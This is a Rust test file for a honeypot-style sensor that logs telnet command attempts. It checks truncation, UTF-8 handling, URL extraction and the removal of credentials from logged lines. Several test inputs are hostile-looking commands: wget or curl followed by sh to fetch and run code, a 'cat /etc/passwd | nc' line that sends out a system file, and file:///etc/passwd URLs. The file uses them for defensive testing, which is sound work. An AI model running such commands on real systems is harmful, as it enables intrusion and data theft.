//! #103 `command.attempt` (field rev 1): what the sensor puts in a `command.attempt` body stays inside every limit of
//! `docs/EVENT_SCHEMA.md`, for boundary and hostile input alike. Pure functions only; nothing here opens a socket.
//! Every body is also checked against `CommandAttempt::check()`, the published JSON Schema and the reader.

#![allow(clippy::unwrap_used)]

use std::num::NonZeroU32;

use chimera_event::{
    COMMAND_URL_SCHEMES, CommandAttempt, Event, MAX_COMMAND_LINE_BYTES, MAX_COMMAND_URL_BYTES,
    MAX_COMMAND_URLS,
};
use chimera_sensor::command::{strip_urls, telnet_login, urls};
use chimera_sensor::config::Config;
use serde_json::{Value, json};

mod common;
use common::Validator;

fn n(i: u32) -> NonZeroU32 {
    NonZeroU32::new(i).unwrap()
}

/// The body for a command line, with every contract check applied to it.
fn body(line: &[u8], truncated: bool) -> CommandAttempt {
    let b = telnet_login(line, truncated, n(1)).expect("a command line");
    assert_contract(&b);
    b
}

/// The envelope around `b`, as the sensor would emit it.
fn event_value(b: &CommandAttempt) -> Value {
    let mut v: Value = serde_json::from_str(include_str!(
        "../../../schemas/examples/command.attempt.json"
    ))
    .unwrap();
    v["data"] = serde_json::to_value(b).unwrap();
    v
}

fn assert_contract(b: &CommandAttempt) {
    b.check().unwrap();
    assert!(
        b.line.len() <= MAX_COMMAND_LINE_BYTES,
        "{} bytes",
        b.line.len()
    );
    if let Some(urls) = &b.urls {
        assert!((1..=MAX_COMMAND_URLS).contains(&urls.len()));
        for u in urls {
            assert!(u.len() <= MAX_COMMAND_URL_BYTES, "{u}");
            assert!(
                COMMAND_URL_SCHEMES
                    .iter()
                    .any(|s| u.starts_with(&format!("{s}://"))),
                "{u}"
            );
            assert!(!u.contains(['?', '#', ' ']), "{u}");
            let authority = u.split("://").nth(1).unwrap().split('/').next().unwrap();
            assert!(!authority.contains('@'), "{u}");
        }
    }
    let value = event_value(b);
    let text = value.to_string();
    // The reader accepts it, and the re-serialised event validates against the published schema.
    let event = Event::from_json(&text).unwrap();
    Validator::new().check_all(&[event]);
    let data = &value["data"];
    for flag in ["truncated", "urls_truncated"] {
        assert!(
            data.get(flag).is_none() || data[flag] == json!(true),
            "{flag}: {text}"
        );
    }
    assert!(!data.to_string().contains("false"), "{text}");
}

// ---------------------------------------------------------------------------------------------------------------
// line: 1024 bytes, character boundary
// ---------------------------------------------------------------------------------------------------------------

#[test]
fn line_of_exactly_1024_bytes_is_not_truncated_and_1025_is() {
    let at = |len: usize| format!("echo {}", "a".repeat(len - 5));
    for len in [1023, 1024] {
        let b = body(at(len).as_bytes(), false);
        assert_eq!(b.line.len(), len);
        assert!(!b.truncated, "{len}");
    }
    let b = body(at(1025).as_bytes(), false);
    assert_eq!(b.line.len(), MAX_COMMAND_LINE_BYTES);
    assert!(b.truncated);
    assert_eq!(b.line, at(1024), "the first 1024 bytes are kept");
    // Far over the limit.
    let b = body(at(100_000).as_bytes(), false);
    assert_eq!(b.line.len(), MAX_COMMAND_LINE_BYTES);
    assert!(b.truncated);
}

#[test]
fn a_line_the_decoy_already_cut_stays_truncated() {
    let b = body(b"echo hi", true);
    assert!(b.truncated);
    // And a short line that was not cut serialises without the member.
    let b = body(b"echo hi", false);
    assert!(!b.truncated);
    assert!(event_value(&b)["data"].get("truncated").is_none());
}

#[test]
fn a_multibyte_character_on_the_boundary_is_never_split() {
    for (ch, width) in [("é", 2usize), ("€", 3), ("😀", 4)] {
        // Put the character so that it starts at every offset around the 1024 boundary.
        for start in (MAX_COMMAND_LINE_BYTES - width - 1)..=(MAX_COMMAND_LINE_BYTES + 1) {
            let text = format!("echo {}{ch}{ch}", "a".repeat(start - 5));
            let b = body(text.as_bytes(), false);
            // The longest prefix of at most 1024 bytes that ends on a character boundary.
            let expected = (0..=MAX_COMMAND_LINE_BYTES)
                .rev()
                .find(|i| text.is_char_boundary(*i))
                .unwrap();
            assert_eq!(b.line.len(), expected, "{ch} at {start}");
            assert!(b.truncated, "{ch} at {start}");
            // The result is valid UTF-8 by construction (a String); no replacement character was introduced.
            assert!(!b.line.contains('\u{fffd}'), "{ch} at {start}");
            assert!(
                text.starts_with(&b.line),
                "{ch} at {start}: a prefix of the input"
            );
        }
    }
}

#[test]
fn a_line_with_a_multibyte_character_ending_exactly_on_1024_is_whole() {
    // 1020 ASCII + one 4-byte character = 1024 bytes.
    let text = format!("echo {}😀", "a".repeat(1020 - 5));
    assert_eq!(text.len(), MAX_COMMAND_LINE_BYTES);
    let b = body(text.as_bytes(), false);
    assert_eq!(b.line, text);
    assert!(!b.truncated);
}

#[test]
fn invalid_utf8_is_replaced_and_still_within_the_limit() {
    // Each invalid byte becomes a three-byte replacement character: the line is cut after that, not before.
    let mut raw = b"echo ".to_vec();
    raw.extend(std::iter::repeat_n(0xffu8, 2000));
    let b = body(&raw, false);
    assert!(b.truncated);
    assert!(b.line.len() <= MAX_COMMAND_LINE_BYTES);
    assert!(b.line.len() >= MAX_COMMAND_LINE_BYTES - 2);
}

// ---------------------------------------------------------------------------------------------------------------
// urls: counts
// ---------------------------------------------------------------------------------------------------------------

fn lines_with_urls(count: usize) -> String {
    let urls: Vec<String> = (0..count)
        .map(|i| format!("http://192.0.2.{i}/a"))
        .collect();
    format!("wget {}", urls.join(" "))
}

#[test]
fn url_counts_zero_one_eight_nine() {
    // 0: the member is omitted, never an empty array.
    let b = body(b"enable", false);
    assert_eq!(b.urls, None);
    assert!(!b.urls_truncated);
    assert!(event_value(&b)["data"].get("urls").is_none());
    for (count, expect_len, expect_flag) in
        [(1, 1, false), (8, 8, false), (9, 8, true), (50, 8, true)]
    {
        let b = body(lines_with_urls(count).as_bytes(), false);
        assert_eq!(b.urls.as_ref().map(Vec::len), Some(expect_len), "{count}");
        assert_eq!(b.urls_truncated, expect_flag, "{count}");
        // The first eight are the ones kept, in order.
        for (i, u) in b.urls.as_ref().unwrap().iter().enumerate() {
            assert_eq!(*u, format!("http://192.0.2.{i}/a"));
        }
        // The line keeps the text of every URL, even those not listed.
        assert_eq!(b.line, lines_with_urls(count));
    }
}

#[test]
fn urls_without_a_host_do_not_count() {
    let (u, more) = urls("wget http:// https:///x ftp://?x tftp://#f http://@/");
    assert!(u.is_empty(), "{u:?}");
    assert!(!more);
    // Nine hostless URLs and one real one: one URL, no overflow.
    let line = format!("wget {} http://192.0.2.1/a", "http:// ".repeat(9));
    let (u, more) = urls(&line);
    assert_eq!(u, vec!["http://192.0.2.1/a"]);
    assert!(!more);
}

#[test]
fn url_length_is_cut_to_256_bytes_on_a_character_boundary() {
    let prefix = "http://192.0.2.1/";
    for path_len in [
        MAX_COMMAND_URL_BYTES - prefix.len() - 1,
        MAX_COMMAND_URL_BYTES - prefix.len(),
        MAX_COMMAND_URL_BYTES - prefix.len() + 1,
        5000,
    ] {
        let line = format!("wget {prefix}{}", "a".repeat(path_len));
        let b = body(line.as_bytes(), false);
        let u = &b.urls.as_ref().unwrap()[0];
        assert_eq!(
            u.len(),
            (prefix.len() + path_len).min(MAX_COMMAND_URL_BYTES)
        );
    }
    // A multibyte character straddling byte 256.
    for ch in ["é", "€", "😀"] {
        for pad in 0..4usize {
            let path = format!(
                "{}{ch}{ch}",
                "a".repeat(MAX_COMMAND_URL_BYTES - prefix.len() - pad)
            );
            let b = body(format!("wget {prefix}{path}").as_bytes(), false);
            let u = &b.urls.as_ref().unwrap()[0];
            assert!(u.len() <= MAX_COMMAND_URL_BYTES, "{ch} {pad}");
            assert!(
                format!("{prefix}{path}").starts_with(u.as_str()),
                "{ch} {pad}"
            );
        }
    }
}

// ---------------------------------------------------------------------------------------------------------------
// urls: schemes
// ---------------------------------------------------------------------------------------------------------------

#[test]
fn disallowed_schemes_are_never_recorded() {
    for scheme in [
        "file",
        "javascript",
        "data",
        "gopher",
        "ssh",
        "ldap",
        "smb",
        "ws",
        "mailto",
        "FILE",
        "JavaScript",
        "Data",
        "GOPHER",
        "sSh",
    ] {
        for text in [
            format!("{scheme}://192.0.2.1/a"),
            format!("{scheme}:///etc/passwd"),
            format!("{scheme}:alert(1)"),
        ] {
            let line = format!("wget {text}");
            let b = body(line.as_bytes(), false);
            assert_eq!(b.urls, None, "{text}");
            assert!(!b.urls_truncated);
        }
    }
    // Next to an allowed one, only the allowed one is recorded.
    let b = body(
        b"wget file:///etc/passwd gopher://192.0.2.1/a http://192.0.2.2/b ssh://192.0.2.3/c data:text/plain,x",
        false,
    );
    assert_eq!(b.urls, Some(vec!["http://192.0.2.2/b".to_owned()]));
}

#[test]
fn allowed_schemes_are_recorded_in_lowercase() {
    let b = body(
        b"wget HTTP://192.0.2.1/a Https://192.0.2.2/b fTp://192.0.2.3/c TFTP://192.0.2.4/d",
        false,
    );
    assert_eq!(
        b.urls.unwrap(),
        vec![
            "http://192.0.2.1/a",
            "https://192.0.2.2/b",
            "ftp://192.0.2.3/c",
            "tftp://192.0.2.4/d"
        ]
    );
}

// ---------------------------------------------------------------------------------------------------------------
// userinfo, query, fragment: stripped from `urls` and from `line`
// ---------------------------------------------------------------------------------------------------------------

#[test]
fn userinfo_query_and_fragment_are_stripped_from_urls_and_from_the_line() {
    let cases = [
        ("http://user@192.0.2.1/a", "http://192.0.2.1/a"),
        ("http://user:pass@192.0.2.1/a", "http://192.0.2.1/a"),
        ("http://:pass@192.0.2.1/a", "http://192.0.2.1/a"),
        (
            "https://u:p@example.test:8443/x/y",
            "https://example.test:8443/x/y",
        ),
        ("http://a@b@192.0.2.1/a", "http://192.0.2.1/a"),
        ("ftp://anonymous:x@192.0.2.1/pub", "ftp://192.0.2.1/pub"),
        ("tftp://u@192.0.2.1/z", "tftp://192.0.2.1/z"),
        ("http://192.0.2.1/a?k=v", "http://192.0.2.1/a"),
        ("http://192.0.2.1/a?", "http://192.0.2.1/a"),
        ("http://192.0.2.1?k=v", "http://192.0.2.1"),
        ("http://192.0.2.1/a#frag", "http://192.0.2.1/a"),
        ("http://192.0.2.1/a?k=v#frag", "http://192.0.2.1/a"),
        ("http://192.0.2.1/a#frag?k=v", "http://192.0.2.1/a"),
        ("http://u:p@192.0.2.1/a?k=v#frag", "http://192.0.2.1/a"),
        (
            "http://u:p@[2001:db8::1]:80/a?k",
            "http://[2001:db8::1]:80/a",
        ),
        // An `@` in the path is path text, not userinfo.
        ("http://192.0.2.1/a@b", "http://192.0.2.1/a@b"),
        ("http://192.0.2.1/u:p@h", "http://192.0.2.1/u:p@h"),
    ];
    for (input, clean) in cases {
        for template in [
            "wget {}",
            "cd /tmp; wget {}; sh x",
            "echo x | curl -O \"{}\" && sh",
        ] {
            let line = template.replace("{}", input);
            let expected_line = template.replace("{}", clean);
            let b = body(line.as_bytes(), false);
            assert_eq!(b.line, expected_line, "line for {line:?}");
            assert_eq!(b.urls, Some(vec![clean.to_owned()]), "urls for {line:?}");
            for secret in ["user", "pass", "k=v", "frag"] {
                if clean.contains(secret) {
                    continue;
                }
                assert!(!b.line.contains(secret), "{secret} left in {:?}", b.line);
            }
        }
    }
}

#[test]
fn stripping_applies_to_every_url_in_the_line_including_those_past_the_eighth() {
    let line = format!(
        "wget {}",
        (0..12)
            .map(|i| format!("http://u{i}:p{i}@192.0.2.{i}/a?k{i}=v#f{i}"))
            .collect::<Vec<_>>()
            .join(" ")
    );
    let b = body(line.as_bytes(), false);
    assert!(b.urls_truncated);
    for i in 0..12 {
        assert!(b.line.contains(&format!("http://192.0.2.{i}/a")), "{i}");
        for secret in [
            format!("u{i}:"),
            format!("p{i}@"),
            format!("k{i}"),
            format!("#f{i}"),
        ] {
            assert!(!b.line.contains(&secret), "{secret} in {:?}", b.line);
        }
    }
}

#[test]
fn stripping_happens_before_the_line_is_cut() {
    // The secret sits before the boundary; after stripping it must not be in the line, and the freed bytes are used.
    let padding = "a".repeat(980);
    let line =
        format!("echo {padding} http://user:secret@192.0.2.1/p?q=1 tail-tail-tail-tail-tail");
    let b = body(line.as_bytes(), false);
    assert!(!b.line.contains("secret") && !b.line.contains("q=1"));
    assert!(b.line.contains("http://192.0.2.1/p tail"));
    // A URL straddling the boundary leaves no userinfo, query or fragment in what is kept.
    let line = format!(
        "echo {} http://user:secret@192.0.2.1/p?q=1#f",
        "a".repeat(1005)
    );
    let b = body(line.as_bytes(), false);
    assert!(b.truncated);
    for s in ["secret", "user", "q=1", "#f"] {
        assert!(!b.line.contains(s), "{s}");
    }
}

#[test]
fn strip_urls_is_idempotent_and_leaves_other_text_alone() {
    for line in [
        "enable",
        "echo http://u:p@h.test/a?b#c ; ftp://x@y/z",
        "wget HTTP://U:P@H.TEST/A?B",
        "cat /etc/passwd | nc 192.0.2.1 80",
        "echo é€😀 http://é:€@😀.test/ü?ö",
    ] {
        let once = strip_urls(line);
        assert_eq!(strip_urls(&once), once, "{line}");
        if !line.contains("://") {
            assert_eq!(once, line);
        }
    }
}

// ---------------------------------------------------------------------------------------------------------------
// flags, off by default
// ---------------------------------------------------------------------------------------------------------------

#[test]
fn flags_are_true_or_omitted_for_every_combination_of_causes() {
    let long = format!("echo {}", "a".repeat(2000));
    let many = lines_with_urls(9);
    for (line, decoy_cut, expect_t, expect_u) in [
        ("enable".to_owned(), false, false, false),
        ("enable".to_owned(), true, true, false),
        (long.clone(), false, true, false),
        (long.clone(), true, true, false),
        (many.clone(), false, false, true),
        (many.clone(), true, true, true),
        (format!("{many} {}", "a".repeat(2000)), false, true, true),
    ] {
        let b = body(line.as_bytes(), decoy_cut);
        assert_eq!((b.truncated, b.urls_truncated), (expect_t, expect_u));
        let data = event_value(&b)["data"].clone();
        let yes = json!(true);
        assert_eq!(data.get("truncated"), expect_t.then_some(&yes));
        assert_eq!(data.get("urls_truncated"), expect_u.then_some(&yes));
    }
}

#[test]
fn command_events_are_off_by_default() {
    let default = chimera_sensor::config::TelnetConfig::default();
    assert!(!default.command_events);
    let capture = "[capture]\nkey_file = \"capture.key\"\nkey_id = \"test-k1\"\n";
    let sensor = "[sensor]\nname = \"lab-01\"\ndeployment_id = \"scs-lab\"\ntenant = \"scs\"\n";
    // The table without the setting, and with it spelled out.
    let c = Config::parse(&format!("{sensor}[telnet]\n{capture}")).unwrap();
    assert!(!c.telnet.unwrap().command_events);
    let c = Config::parse(&format!(
        "{sensor}[telnet]\ncommand_events = false\n{capture}"
    ))
    .unwrap();
    assert!(!c.telnet.unwrap().command_events);
    let c = Config::parse(&format!(
        "{sensor}[telnet]\ncommand_events = true\n{capture}"
    ))
    .unwrap();
    assert!(c.telnet.unwrap().command_events);
    // The shipped example turns nothing on.
    let example = include_str!("../../../chimera.example.toml");
    assert!(
        example
            .lines()
            .any(|l| l.trim_start().starts_with("command_events = false"))
    );
    assert!(
        !example
            .lines()
            .any(|l| l.trim_start().starts_with("command_events = true"))
    );
}

#[test]
fn passwords_and_usernames_that_are_not_commands_make_no_body() {
    for line in ["root", "admin", "", "   ", "guest", "x"] {
        assert!(
            telnet_login(line.as_bytes(), false, n(1)).is_none(),
            "{line:?}"
        );
    }
    // A URL alone is not a command.
    assert!(telnet_login(b"http://192.0.2.1/a", false, n(1)).is_none());
}

// ---------------------------------------------------------------------------------------------------------------
// Further URL extraction and reader cases.
// ---------------------------------------------------------------------------------------------------------------

#[test]
fn only_listed_schemes_are_recorded_for_unlisted_prefixes() {
    for line in [
        "wget sftp://192.0.2.1/a",
        "wget xhttp://192.0.2.1/a",
        "wget shttp://192.0.2.1/a",
    ] {
        assert_eq!(body(line.as_bytes(), false).urls, None, "{line}");
    }
}

#[test]
fn userinfo_is_stripped_whatever_it_contains() {
    for userinfo in ["u;p", "u|p", "u&p", "u'p", "u(p", "u p", "u:p\u{a0}q"] {
        let line = format!("wget http://{userinfo}@192.0.2.1/a");
        let b = body(line.as_bytes(), false);
        assert_eq!(b.line, "wget http://192.0.2.1/a", "{line:?}");
        assert_eq!(
            b.urls,
            Some(vec!["http://192.0.2.1/a".to_owned()]),
            "{line:?}"
        );
    }
}

/// #58 phase 1 (field rev 2, proposed): `telnet.command_digest` is off by default, needs `command_events` and the keyed
/// capture mode, and is not turned on by the shipped example.
#[test]
fn command_digest_is_off_by_default_and_needs_command_events_and_the_keyed_mode() {
    assert!(!chimera_sensor::config::TelnetConfig::default().command_digest);
    let sensor = "[sensor]\nname = \"lab-01\"\ndeployment_id = \"scs-lab\"\ntenant = \"scs\"\n";
    let keyed = "[capture]\nkey_file = \"capture.key\"\nkey_id = \"test-k1\"\n";
    let on = "[telnet]\ncommand_events = true\ncommand_digest = true\n";
    let c = Config::parse(&format!("{sensor}{on}{keyed}")).unwrap();
    assert!(c.telnet.unwrap().command_digest);
    // Without command_events.
    let err =
        Config::parse(&format!("{sensor}[telnet]\ncommand_digest = true\n{keyed}")).unwrap_err();
    assert!(err.to_string().contains("command_events"), "{err}");
    // Without the keyed mode: a line hash is never a plain digest.
    for capture in [
        "[capture]\npassword = \"none\"\n",
        "[capture]\npassword = \"plain\"\nallow_plain = true\n",
    ] {
        let err = Config::parse(&format!("{sensor}{on}{capture}")).unwrap_err();
        assert!(err.to_string().contains("hmac_sha256"), "{capture}: {err}");
    }
    // The shipped example turns nothing on.
    let example = include_str!("../../../chimera.example.toml");
    assert!(
        !example
            .lines()
            .any(|l| l.trim_start().starts_with("command_digest = true"))
    );
}
